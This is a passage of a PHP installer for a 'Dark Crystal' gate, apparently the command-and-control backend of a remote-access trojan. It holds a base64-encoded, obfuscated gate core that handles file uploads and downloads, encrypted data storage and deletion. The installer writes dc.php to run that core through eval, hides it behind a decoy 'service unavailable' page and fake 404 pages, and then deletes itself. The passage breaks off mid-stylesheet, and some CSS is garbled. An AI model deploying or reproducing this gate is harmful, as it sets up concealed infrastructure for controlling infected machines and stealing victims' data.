X19fX19fX19fX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykpKSk7fWlmKCFlbXB0eSgkX1BPU1RbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMTYwKV0gLl80NzkwOTc4MzIoMTYxKSldKSl7JF9fX19fX19fX19fX19fX19fX19fX19fPWJhc2U2NF9kZWNvZGUoc3RycmV2KCRfUE9TVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigxNjIpXSAuXzQ3OTA5NzgzMigxNjMpKV0pKTskX19fX19fX19fX19fX19fX19fX19fX19fPXBhdGhpbmZvKCRfX19fX19fX19fX19fX19fX19fX19fXylbXzQ3OTA5NzgzMigxNjQpXTtpZigkX19fX19fX19fX19fX19fX19fX19fX19fID09IG51bGwpeyRfX19fX19fX19fX19fX19fX19fX19fX189ZXhwbG9kZSgkX19fX19fX19fLCRfX19fX19fX19fX19fX19fX19fX19fXylbcm91bmQoMCswLjUrMC41KV07fWlmKCFjdHlwZV9wcmludCgkX19fX19fX19fX19fX19fX19fX19fX18pb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE2NSlvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTY2KW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNjcpb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE2OClvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTY5KW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNzApb3IgJF9fX19fX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE3MSlvciAkX19fX19fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTcyKW9yICRfX19fX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxNzMpKXJldHVybjttb3ZlX3VwbG9hZGVkX2ZpbGUoJF9GSUxFU1ttZDUoJF9fX19fX19fX19fX19fX19fX19fX19fKV1bXzQ3OTA5NzgzMigxNzQpXSwkX19fX19fXyAuXzQ3OTA5NzgzMigxNzUpIC4kX19fX19fX19fX19fX19fX19fX19fX18pO31pZighZW1wdHkoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMTc2KV0gLl80NzkwOTc4MzIoMTc3KSldKSl7JF9fX19fX19fX19fX19fX19fX19fX19fX189anNvbl9kZWNvZGUoYmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMTc4KV0gLl80NzkwOTc4MzIoMTc5KSldKSksdHJ1ZSk7Zm9yZWFjaCgkX19fX19fX19fX19fX19fX19fX19fX19fXyBhcyAkX19fX19fX19fX19fX19fX19fKXskX19fX19fX19fX19fX19fX19fXz0kX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDE4MCldIC5fNDc5MDk3ODMyKDE4MSkpXTskX19fX19fX19fX19fX19fX19fX189c3RyX3JlcGxhY2UoXzQ3OTA5NzgzMigxODIpLF80NzkwOTc4MzIoMTgzKSwkX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDE4NCldIC5fNDc5MDk3ODMyKDE4NSkpXSk7JF9fX19fX19fX19fX19fX19fX19fX189YmFzZTY0X2RlY29kZSgkX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDE4NildIC5fNDc5MDk3ODMyKDE4NykpXSk7aWYoISRfX19fX19fX19fX19fX19fKXtpZihzaGExKCRfX19fX19fX19fX19fX19fX19fKSE9IGJhc2U2NF9kZWNvZGUoc3RycmV2KCRfR0VUW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDE4OCldIC5fNDc5MDk3ODMyKDE4OSkpXSkpb3Igc3RybGVuKCRfX19fX19fX19fX19fX19fX19fKSE9IHJvdW5kKDArMTArMTArMTArMTApb3Igc3RybGVuKCRfX19fX19fX19fX19fX19fX19fXykhPSByb3VuZCgwKzEzLjMzMzMzMzMzMzMzMysxMy4zMzMzMzMzMzMzMzMrMTMuMzMzMzMzMzMzMzMzKSl7cmV0dXJuO319aWYoIWN0eXBlX3ByaW50KCRfX19fX19fX19fX19fX19fX19fXylvciFjdHlwZV9wcmludCgkX19fX19fX19fX19fX19fX19fXylvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxOTApb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTkxKW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE5MilvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxOTMpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTk0KW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE5NSlvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigxOTYpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMTk3KW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDE5OCkpY29udGludWU7ZmlsZV9wdXRfY29udGVudHMoJF9fX19fX18gLl80NzkwOTc4MzIoMTk5KSAuJF9fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX18gLiRfX19fX19fX19fX19fX19fX19fXyxsXyhsX18oZmlsZV9nZXRfY29udGVudHMoJF9fX19fX18gLl80NzkwOTc4MzIoMjAwKSAuJF9fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX18gLiRfX19fX19fX19fX19fX19fX19fXyksbWQ1KCRfX19fX19fX19fX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykpKSAuJF9fX19fX19fX19fX19fX19fX19fX18sbWQ1KCRfX19fX19fX19fX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykpKSk7fX1pZighZW1wdHkoYmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjAxKV0gLl80NzkwOTc4MzIoMjAyKSldKSkpYW5kICRfX19fX19fX19fX19fX19fID09IHRydWUpeyRfX19fX19fX19fX189YXJyYXkoKTskX19fX19fX19fX19fX19fX19fX19fX19fX189anNvbl9kZWNvZGUoYmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjAzKV0gLl80NzkwOTc4MzIoMjA0KSldKSksdHJ1ZSk7JF9fX19fX19fX19fX19fX19fX19fPSRfX19fX19fX19fX19fX19fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMDUpXSAuXzQ3OTA5NzgzMigyMDYpKV07JF9fX19fX19fX19fX19fX19fPSRfX19fX19fX19fX19fX19fX19fX19fX19fX1ttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMDcpXSAuXzQ3OTA5NzgzMigyMDgpKV07JF9fX19fX19fX19fX19fX19fX19fX19fX19fXz0kX19fX19fX19fX19fX19fX19fX19fX19fX19bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjA5KV0gLl80NzkwOTc4MzIoMjEwKSldO2lmKCRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDIxMSlvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigyMTIpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMjEzKW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDIxNClvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigyMTUpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMjE2KW9yICRfX19fX19fX19fX19fX19fX19fXyA9PSBfNDc5MDk3ODMyKDIxNylvciAkX19fX19fX19fX19fX19fX19fX18gPT0gXzQ3OTA5NzgzMigyMTgpb3IgJF9fX19fX19fX19fX19fX19fX19fID09IF80NzkwOTc4MzIoMjE5KSlyZXR1cm47JF9fX19fX19fX19fX19fX19fX19fX19fX19fX189Z2xvYigkX19fX19fXyAuXzQ3OTA5NzgzMigyMjApIC4kX19fX19fX19fIC4kX19fX19fX19fX19fX19fX19fX18pO2ZvcmVhY2goJF9fX19fX19fX19fX19fX19fX19fX19fX19fX18gYXMgJF9fX19fX19fX19fX19fX19fXyl7JF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fPWJhc2VuYW1lKCRfX19fX19fX19fX19fX19fX18sJF9fX19fX19fXyAuJF9fX19fX19fX19fX19fX19fX19fKTskX19fX19fX19fX19fWyRfX19fX19fX19fX19fX19fX19fX19fX19fX19fX11bbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjIxKV0gLl80NzkwOTc4MzIoMjIyKSldPSRfX19fX19fX19fX19fX19fX19fX19fX19fX19fXztpZigkX19fX19fX19fX19fX19fX18gPT0gdHJ1ZSl7JF9fX19fX19fX19fX1skX19fX19fX19fX19fX19fX19fX19fX19fX19fX19dW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDIyMyldIC5fNDc5MDk3ODMyKDIyNCkpXT1iYXNlNjRfZW5jb2RlKGxfXyhmaWxlX2dldF9jb250ZW50cygkX19fX19fX19fX19fX19fX19fKSxtZDUoJF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fIC5jcmMzMigkX19fX19fIC4kX19fX18gLiRfX19fX19fXykpKSk7JF9fX19fX19fX19fX1skX19fX19fX19fX19fX19fX19fX19fX19fX19fX19dW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDIyNSldIC5fNDc5MDk3ODMyKDIyNikpXT1iYXNlNjRfZW5jb2RlKGRhdGUoXzQ3OTA5NzgzMigyMjcpLGZpbGVtdGltZSgkX19fX19fX19fX19fX19fX19fKSkpOyRfX19fX19fX19fX19bJF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fXVttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMjgpXSAuXzQ3OTA5NzgzMigyMjkpKV09YmFzZTY0X2VuY29kZShkYXRlKF80NzkwOTc4MzIoMjMwKSkpO31pZihjb3VudCgkX19fX19fX19fX19fX19fX19fX19fX19fX19fKT5yb3VuZCgwKSl7Zm9yZWFjaCgkX19fX19fX19fX19fX19fX19fX19fX19fX19fIGFzICRfX19fX19fX19fX19fX19fX19fX19fX19fX19fX18peyRfX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fPWJhc2U2NF9kZWNvZGUoJF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fXyk7JF9fX19fX19fX19fX1skX19fX19fX19fX19fX19fX19fX19fX19fX19fX19dW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDIzMSldIC5fNDc5MDk3ODMyKDIzMikpXVttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMzMpXSAuJF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fX18pXT1iYXNlNjRfZW5jb2RlKGxfXyhmaWxlX2dldF9jb250ZW50cygkX19fX19fXyAuXzQ3OTA5NzgzMigyMzQpIC4kX19fX19fX19fX19fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX18gLnNoYTEoJF9fX19fX19fX19fX19fX19fX19fX19fX19fX19fX18gLiRfX19fX19fX19fX19fX19fX19fX19fX19fX19fXykpLG1kNSgkX19fX19fX19fX19fX19fX19fX19fX19fX19fX18gLmNyYzMyKCRfX19fX18gLiRfX19fXyAuJF9fX19fX19fKSkpKTt9fX1lY2hvKHN0cnJldihiYXNlNjRfZW5jb2RlKGpzb25fZW5jb2RlKCRfX19fX19fX19fX18pKSkpO31pZighZW1wdHkoYmFzZTY0X2RlY29kZShzdHJyZXYoJF9HRVRbbWQ1KCRfU0VSVkVSW180NzkwOTc4MzIoMjM1KV0gLl80NzkwOTc4MzIoMjM2KSldKSkpYW5kICRfX19fX19fX19fX19fX19fID09IHRydWUpeyRfX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fXz1qc29uX2RlY29kZShiYXNlNjRfZGVjb2RlKHN0cnJldigkX0dFVFttZDUoJF9TRVJWRVJbXzQ3OTA5NzgzMigyMzcpXSAuXzQ3OTA5NzgzMigyMzgpKV0pKSx0cnVlKTtmb3JlYWNoKCRfX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fXyBhcyAkX19fX19fX19fX19fX19fX19fKXskX19fX19fX19fX19fX19fX19fXz0kX19fX19fX19fX19fX19fX19fW21kNSgkX1NFUlZFUltfNDc5MDk3ODMyKDIzOSldIC5fNDc5MDk3ODMyKDI0MCkpXTskX19fX19fX19fX19fX19fX19fX19fX19fX19fXz1nbG9iKCRfX19fX19fIC5fNDc5MDk3ODMyKDI0MSkgLiRfX19fX19fX19fX19fX19fX19fIC4kX19fX19fX19fIC5fNDc5MDk3ODMyKDI0MikpO2ZvcmVhY2goJF9fX19fX19fX19fX19fX19fX19fX19fX19fX18gYXMgJF9fX19fX19fX19fX19fX19fXyl7dW5saW5rKCRfX19fX19fX19fX19fX19fX18pO319fQ==';

/*
 * Guard layer prepended to dc.php. __DC_WORKDIR__ is replaced with the
 * random work directory at install time.
 */
$dc_guard = <<<'DCGUARD'
<?php
/*
 * Dark Crystal gate - dc.php
 * Main entry for panel/stub builds configured with NET_ScriptName = "dc".
 * Legacy clients still pointing at L1nc0In.php are served by a small shim there.
 */
error_reporting(0); ini_set("display_errors","0"); ini_set("log_errors","0");
$DC_WORKDIR = "__DC_WORKDIR__";
if (isset($_SERVER["SERVER_NAME"]) && strpos($_SERVER["SERVER_NAME"], ":") !== false) {
    $_SERVER["SERVER_NAME"] = substr($_SERVER["SERVER_NAME"], 0, strpos($_SERVER["SERVER_NAME"], ":"));
}

/* ---------- guard layer ---------- */
$dc_host  = isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : '';

$dc_wd    = isset($GLOBALS['DC_WORKDIR']) ? $GLOBALS['DC_WORKDIR'] : '__DC_WORKDIR__';
$dc_ip    = isset($_SERVER['HTTP_CLIENT_IP']) && $_SERVER['HTTP_CLIENT_IP'] !== ''
            ? $_SERVER['HTTP_CLIENT_IP']
            : (isset($_SERVER['HTTP_X_FORWARDED_FOR']) && $_SERVER['HTTP_X_FORWARDED_FOR'] !== ''
                ? $_SERVER['HTTP_X_FORWARDED_FOR']
                : (isset($_SERVER['REMOTE_ADDR']) ? $_SERVER['REMOTE_ADDR'] : '0.0.0.0'));

$dc_routes = array(
    'gettoken', 'gettoken_uid', 'val', 'token', 'tkn', 'token_uid', 'password',
    'getallbyext', 'delallbyname', 'lastmodificationtime', 'nowtime', 'additionaldata',
    'getdata', 'setdata', 'adddata', 'getcommandstatus',
    'downloadsafefile', 'downloadsafefile_name',
    'uploadsafefile', 'uploadsafefile_name', 'uploadfile', 'uploadfile_name',
    'status', 'workdir', 'ipinfo', 'name', 'extension', 'data', 'val2'
);

$dc_names = array();
foreach ($dc_routes as $dc_r) { $dc_names[md5($dc_host . $dc_r)] = 1; }

$dc_has_route = false;
foreach (array_keys($_GET + $_POST) as $dc_k) {
    if (isset($dc_names[$dc_k])) { $dc_has_route = true; break; }
}

if (!$dc_has_route) { dc_honeypot(); }

/* no per-request disk writes here: rate limiting and logging add 2-3 file
   operations to every request, which is what makes streams stutter. */

function dc_honeypot()
{
    if (function_exists('http_response_code')) { http_response_code(200); }
    header('Content-Type: text/html; charset=utf-8');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    $dc_t = mt_rand(1400, 2600);
    $dc_s = '';
    for ($dc_i = 0; $dc_i < $dc_t; $dc_i++) { $dc_s .= chr(mt_rand(32, 126)); }
    echo '<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">'
       . '<title>Service Temporarily Unavailable</title>'
       . '<meta name="robots" content="noindex,nofollow">'
       . '<style>
:root{
  --bg-1:#22242a;
  --bg-2:#34373d;
  --bg-3:#55595f;
  --card:rgba(38,40,45,.78);
  --line:rgba(255,255,255,.09);
  --text:#e9ebef;
  --muted:#a4a9b0;
  --silver-1:#5b5f66;
  --silver-2:#9aa0a8;
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%}
body{
  background:var(--bg-1);
  color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",Roboto,Inter,Helvetica,Arial,sans-serif;
  display:flex;align-items:center;justify-content:center;
  min-height:100vh;padding:24px;position:relative;overflow:hidden;
}
/* iridescent steel backdrop */
body::before{
  content:"";position:fixed;inset:-20%;z-index:0;pointer-events:none;
  background:linear-gradient(125deg,
    #22242a 0%, #34373d 18%, #55595f 34%, #6d7178 46%,
    #55595f 58%, #34373d 76%, #22242a 100%);
  background-size:280% 280%;
  animation:shift 22s ease-in-out infinite;
  filter:saturate(.9);
}
body::after{
  content:"";position:fixed;inset:0;z-index:0;pointer-events:none;
  background:radial-gradient(120% 90% at 50% 0%,rgba(255,255,255,.10),transparent 55%),
             radial-gradient(120% 90% at 50% 100%,rgba(0,0,0,.35),transparent 60%);
}
@keyframes shift{
  0%,100%{background-position:0% 50%}
  50%{background-position:100% 50%}
}

.card{
  position:relative;z-index:1;width:min(400px,100%);
  background:var(--card);
  border:1px solid var(--line);
  border-radius:14px;
  padding:30px 28px 26px;
  backdrop-filter:blur(16px) saturate(120%);
  -webkit-backdrop-filter:blur(16px) saturate(120%);
  box-shadow:0 20px 55px rgba(0,0,0,.5), inset 0 1px 0 rgba(255,255,255,.07);
  animation:cardIn .45s cubic-bezier(.22,.61,.36,1) both;
}
@keyframes cardIn{from{opacity:0;transform:translateY(12px) scale(.99)}to{opacity:1;transform:none}}

h1{font-size:1.12rem;font-weight:650;letter-spacing:-.01em}
form{margin-top:22px}
label{display:block;font-size:.72rem;letter-spacing:.1em;text-transform:uppercase;
  color:var(--muted);margin-bottom:7px}
.field{position:relative}
.field input{
  width:100%;padding:11px 12px 11px 38px;
  background:rgba(20,21,24,.55);border:1px solid rgba(255,255,255,.12);border-radius:8px;
  color:var(--text);font-size:.92rem;
  transition:border-color .18s,box-shadow .18s,background .18s;
}
.field input::placeholder{color:#7d838b}
.field input:focus{outline:none;border-color:rgba(255,255,255,.32);
  background:rgba(20,21,24,.75);box-shadow:0 0 0 3px rgba(255,255,255,.08)}
.field svg{position:absolute;left:12px;top:50%;transform:translateY(-50%);opacity:.55}
.field input:focus ~ svg{opacity:.9}

.btn{
  position:relative;overflow:hidden;
  margin-top:16px;width:100%;padding:12px 16px;border:0;border-radius:8px;cursor:pointer;
  background:linear-gradient(115deg,var(--silver-1),var(--silver-2),var(--silver-1));
  color:#15171a;font-size:.92rem;font-weight:700;letter-spacing:.01em;
  box-shadow:0 6px 18px rgba(0,0,0,.35), inset 0 1px 0 rgba(255,255,255,.35);
  transition:transform .12s,box-shadow .2s;
}
.btn:hover{box-shadow:0 8px 24px rgba(0,0,0,.45), inset 0 1px 0 rgba(255,255,255,.45)}
.btn:active{transform:translateY(1px)}
.btn:focus-visible{outline:2px solid rgba(255,255,255,.7);outline-offset:2px}
.btn::after{content:"";position:absolute;top:0;left:-70%;width:45%;height:100%;
  background:linear-gradient(100deg,transparent,rgba(255,255,255,.55),transparent);
  transform:skewX(-18deg);animation:sweep 3.4s ease-in-out infinite}
@keyframes sweep{0%{left:-70%}55%,100%{left:130%}}

.foot{margin-top:22px;padding-top:16px;border-top:1px solid var(--line);
  display:flex;justify-content:center}
.foot a{display:inline-flex;align-items:center;gap:8px;color:var(--muted);
  text-decoration:none;font-size:.82rem;padding:6px 10px;border-radius:6px;
  transition:color .18s,background .18s}
.foot a:hover{color:var(--text);background:rgba(255,255,255,.06)}
.foot svg{opacity:.8}

.overlay{position:fixed;inset:0;z-index:9;display:none;align-items:center;justify-content:center;
  background:rgba(24,25,28,.78);backdrop-filter:blur(3px)}
.overlay.on{display:flex;animation:fadeIn .2s ease both}
@keyframes fadeIn{from{opacity:0}to{opacity:1}}
.overlay .box{text-align:center}
.ring{width:40px;height:40px;margin:0 auto 12px;position:relative}
.ring i{position:absolute;inset:0;border-radius:50%;border:2px solid transparent;
  border-top-color:var(--silver-2);border-right-color:rgba(255,255,255,.25);
  animation:spin .9s linear infinite}
.ring i:nth-child(2){inset:6px;border-top-color:rgba(255,255,255,.25);border-right-color:var(--silver-2);
  animation-direction:reverse;animation-duration:.7s}
@keyframes spin{to{transform:rotate(360deg)}}
.overlay p{font-size:.84rem;color:var(--muted)}

.done{display:none;text-align:left}
.done.on{display:block;animation:cardIn .35s cubic-bezier(.22,.61,.36,1) both}
to{transform:scale(1);opacity:1}}
.done h2{font-size:1rem;font-weight:650;margin-bottom:6px}
.done p{color:var(--muted);font-size:.85rem;line-height:1.6}
.addr{margin:12px 0 0;padding:11px 12px;border-radius:8px;background:rgba(20,21,24,.5);
  border:1px solid rgba(255,255,255,.12);
  font-family:ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;
  font-size:.8rem;color:var(--text);word-break:break-all;user-select:all}
.note{margin-top:8px;font-size:.74rem;color:var(--muted)}
@media (max-width:420px){.card{padding:24px 20px 22px}}
</style></head><body><div class="b">'
       . '<div class="d">&#9679;</div>'
       . '<p>The service is temporarily unavailable.<br>Please try again later.</p>'
       . '<small>ref ' . substr(md5(microtime(true) . $dc_ip), 0, 12) . '</small>'
       . '<div style="display:none" aria-hidden="true">' . $dc_s . '</div>'
       . '</div></body></html>';
    exit;
}

/* ---------- gate core (protocol unchanged) ---------- */
DCGUARD;

/* anti-dokatka fallback (no external requests — hosting may block them) */
$dc_antidoka = <<<'DCDOKA'
<!DOCTYPE html><html lang="en"><head><meta charset="utf-8">
<title>404 Not Found</title>
<meta name="robots" content="noindex,nofollow">
<style>
html,body{margin:0;height:100%;background:#eef0f3}
body{display:flex;align-items:center;justify-content:center;color:#8a90a2;
font:14px/1.5 system-ui,-apple-system,sans-serif;text-align:center}
.c{opacity:.8}
</style></head><body><div class="c">
<svg width="40" height="40" viewBox="0 0 52 52" fill="none" aria-hidden="true">
<polygon points="26,3 48,16 48,36 26,49 4,36 4,16" fill="#c9ced4"/>
</svg>
<div style="margin-top:12px;letter-spacing:.2em;font-size:10px">404</div>
</div></body></html>
DCDOKA;

/* ---------- request state ---------- */
$dc_page = isset($_POST['instserv']) ? 'install' : 'form';

$dc_https = (!empty($_SERVER['HTTPS']) && strtolower($_SERVER['HTTPS']) !== 'off')
    || (isset($_SERVER['SERVER_PORT']) && (int)$_SERVER['SERVER_PORT'] === 443)
    || (isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && strtolower($_SERVER['HTTP_X_FORWARDED_PROTO']) === 'https')
    || (isset($_SERVER['HTTP_X_FORWARDED_SSL']) && strtolower($_SERVER['HTTP_X_FORWARDED_SSL']) === 'on')
    || (isset($_SERVER['HTTP_FRONT_END_HTTPS']) && strtolower($_SERVER['HTTP_FRONT_END_HTTPS']) === 'on');
$dc_scheme   = $dc_https ? 'https' : 'http';
$dc_hostname = isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : 'localhost';
$dc_port     = isset($_SERVER['SERVER_PORT']) ? (int)$_SERVER['SERVER_PORT'] : 80;
if (!in_array($dc_port, array(80, 443), true)) { $dc_hostname .= ':' . $dc_port; }

if ($dc_page === 'install') {
    $dc_pass = isset($_POST['serverpass']) ? $_POST['serverpass'] : '';
    if ($dc_pass === '') {
        $dc_result = '<div class="done on"><h2>Password required</h2><p>No password was provided.</p></div>';
    } else {
        $dc_md5pass = md5($dc_pass);

        /* gate core with real values */
        $dc_code = str_replace(
            array('REPLACEMDPASS', 'REPLACEFOLDERNAME'),
            array($dc_md5pass, $dc_folder),
            dc_b64($dc_src)
        );
        $dc_blob  = base64_encode($dc_code);
        $dc_guard = str_replace('__DC_WORKDIR__', $dc_folder, $dc_guard);

        /* dc.php = guard + core */
        $dc_gate   = $dc_guard . "\neval(base64_decode(\"" . $dc_blob . "\"));\n";
        $dc_legacy = "<?php\nrequire __DIR__ . '/dc.php';\n";

        dc_chmod644('.htaccess', "\nOptions -Indexes\n\nphp_value memory_limit 512M\nphp_value post_max_size 150000M\nphp_value upload_max_filesize 150000M\nphp_value max_input_vars 1800\nphp_value max_execution_time 300\nphp_value max_input_time 300");
        dc_chmod644('dc.php', $dc_gate);
        dc_chmod644('L1nc0In.php', $dc_legacy);
        dc_chmod644('dildokatka.html', $dc_antidoka);
        dc_chmod644('index.html', "<html><head>\n    <title>404 Not Found</title>\n    </head><body>\n    <h1>Not Found</h1>\n    <p>The requested URL was not found on this server.</p>\n    <hr>\n\n    </body></html>");
        dc_chmod644('index.php', "<?php include(\"/opt/index.php\") ?>\n");
        @mkdir($dc_folder, 0755);

        $dc_url   = $dc_scheme . '://' . $dc_hostname . '/@==gbJBzYuFDT';
        $dc_result =
            '<div class="done on">'
            . '<h2>Installation successful</h2>'
            . '<div class="addr">' . htmlspecialchars($dc_url) . '</div>'
            . '</div>';
        @unlink(__FILE__);
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Dark Crystal Setup</title>
<style>
:root{
  --bg-1:#22242a;
  --bg-2:#34373d;
  --bg-3:#55595f;
  --card:rgba(38,40,45,.78);
  --line:rgba(255,255,255,.09);
  --text:#e9ebef;
  --muted:#a4a9b0;
  --silver-1:#5b5f66;
  --silver-2:#9aa0a8;
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%}
body{
  background:var(--bg-1);
  color:var(--text);
  font-family:system-ui,-apple-system,"Segoe UI",Roboto,Inter,Helvetica,Arial,sans-serif;
  display:flex;align-items:center;justify-content:center;
  min-height:100vh;padding:24px;position:relative;overflow:hidden;
}
/* iridescent steel backdrop */
body::before{
  content:"";position:fixed;inset:-20%;z-index:0;pointer-events:none;
  background:linear-gradient(125deg,
    #22242a 0%, #34373d 18%, #55595f 34%, #6d7178 46%,
    #55595f 58%, #34373d 76%, #22242a 100%);
  background-size:280% 280%;
  animation:shift 22s ease-in-out infinite;
  filter:saturate(.9);
}
body::after{
  content:"";position:fixed;inset:0;z-index:0;pointer-events:none;
  background:radial-gradient(120% 90% at 50% 0%,rgba(255,255,255,.10),transparent 55%),
             radial-gradient(120% 90% at 50% 100%,rgba(0,0,0,.35),transparent 60%);
}
@keyframes shift{
  0%,100%{background-position:0% 50%}
  50%{background-position:100% 50%}
}

.card{
  position:relative;z-index:1;width:min(400px,100%);
  background:var(--card);
  border:1px solid var(--line);
  border-radius:14px;
  padding:30px 28px 26px;
  backdrop-filter:blur(16px) saturate(120%);
  -webkit-backdrop-filter:blur(16px) saturate(120%);
  box-shadow:0 20px 55px rgba(0,0,0,.5), inset 0 1px 0 rgba(255,255,255,.07);
  animation:cardIn .45s cubic-bezier(.22,.61,.36,1) both;
}
@keyframes cardIn{from{opacity:0;transform:translateY(12px) scale(.99)}to{opacity:1;transform:none}}

h1{font-size:1.12rem;font-weight:650;letter-spacing:-.01em}
form{margin-top:22px}
label{display:block;font-size:.72rem;letter-spacing:.1em;text-transform:uppercase;
  color:var(--muted);margin-bottom:7px}
.field{position:relative}
.field input{
  width:100%;padding:11px 12px 11px 38px;
  background:rgba(20,21,24,.55);border:1px solid rgba(255,255,255,.12);border-radius:8px;
  color:var(--text);font-size:.92rem;
  transition:border-color .18s,box-shadow .18s,background .18s;
}
.field input::placeholder{color:#7d838b}
.field input:focus{outline:none;border-color:rgba(255,255,255,.32);
  background:rgba(20,21,24,.75);box-shadow:0 0 0 3px rgba(255,255,255,.08)}
.field svg{position:absolute;left:12px;top:50%;transform:translateY(-50%);opacity:.55}
.field input:focus ~ svg{opacity:.9}

.btn{
  position:relative;overflow:hidden;
  margin-top:16px;width:100%;padding:12px 16px;border:0;border-radius:8px;cursor:pointer;
  background:linear-gradient(115deg,var(--silver-1),var(--silver-2),var(--silver-1));
  color:#15171a;font-size:.92rem;font-weight:700;letter-spacing:.01em;
  box-shadow:0 6px 18px rgba(0,0,0,.35), inset 0 1px 0 rgba(255,255,255,.35);
  transition:transform .12s,box-shadow .2s;
}
.btn:hover{box-shadow:0 8px 24px rgba(0,0,0,.45), inset 0 1px 0 rgba(255,255,255,.45)}
.btn:active{transform:translateY(1px)}
.btn:focus-visible{outline:2px solid rgba(255,255,255,.7);outline-offset:2px}
.btn::after{content:"";position:absolute;top:0;left:-70%;width:45%;height:100%;
  background:linear-gradient(100deg,transparent,rgba(255,255,255,.55),transparent);
  transform:skewX(-18deg);animation:sweep 3.4s ease-in-out infinite}
@keyframes sweep{0%{left:-70%}55%,100%{left:130%}}

.foot{margin-top:22px;padding-top:16px;border-top:1px solid var(--line);
  display:flex;justify-content:center}
.foot a{display:inline-flex;align-items:center;gap:8px;color:var(--muted);
  text-decoration:none;font-size:.82rem;padding:6px 10px;border-radius:6px;
  transition:color .18s,background .18s}
.foot a:hover{color:var(--text);background:rgba(255,255,255,.06)}
.foot svg{opacity:.8}

.overlay{position:fixed;inset:0;z-index:9;display:none;align-items:center;justify-content:center;
  background:rgba(24,25,28,.78);backdrop-filter:blur(3px)}
.overlay.on{display:flex;animation:fadeIn .2s ease both}
@keyframes fadeIn{from{opacity:0}to{opacity:1}}
.overlay .box{text-align:center}
.ring{width:40px;height:40px;margin:0 auto 12px;position:relative}
